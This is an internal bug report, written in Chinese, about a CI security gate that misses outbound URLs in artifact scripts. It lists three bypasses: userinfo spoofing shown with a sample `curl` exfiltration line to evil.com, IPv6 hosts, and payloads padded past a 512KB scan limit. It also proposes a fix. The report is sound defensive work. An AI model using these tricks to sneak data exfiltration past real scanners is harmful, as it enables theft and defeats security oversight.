---
status: 调查中
severity: P1
opened: 2026-12-23
---

# BUG-1057：g-b1-artifact 允许 URL userinfo 欺骗、漏 IPv6 且只扫前 512KB

> 严重级别：P1（重要）｜发现：2026-12-23｜状态：调查中
> 来源：第六轮只报不修，详见 [研究题名页](../research/bug-hunt-round6/README.md)

## 症状
制品脚本写 `curl https://trusted.com@evil.com/exfil` 时 `URL_RE` 抽出 `trusted.com` 放行；`http://[::1]:8080/exfil` 零命中；填充 512KB 注释后的注入/外发荷载完全漏扫。

## 运行面
checks（安全门禁）

## 复现
```sh
sed -n '84,88p;158,192p' checks/lib/ci-security-gates/g-b1-artifact.ts
# URL_RE 未排除 userinfo@ 与 IPv6；probeRead 上限 512 * 1024
```

## 根因与证据
`checks/lib/ci-security-gates/g-b1-artifact.ts`（L86,160,173-190）。

## 失败类与同类排查
双解析 URL 差异 / 截断漏扫。（[failure classes](../../tests/failure-classes.md)）。

## 修复方案与范围
使用 `new URL()` 提取真实 `hostname`（兼容 userinfo 与 IPv6），对超过 512KB 的文本文件分块流式扫描或拒收未全扫。

## 已修判定
上述 3 类绕过样本均被 `g-b1-artifact` 拦截。
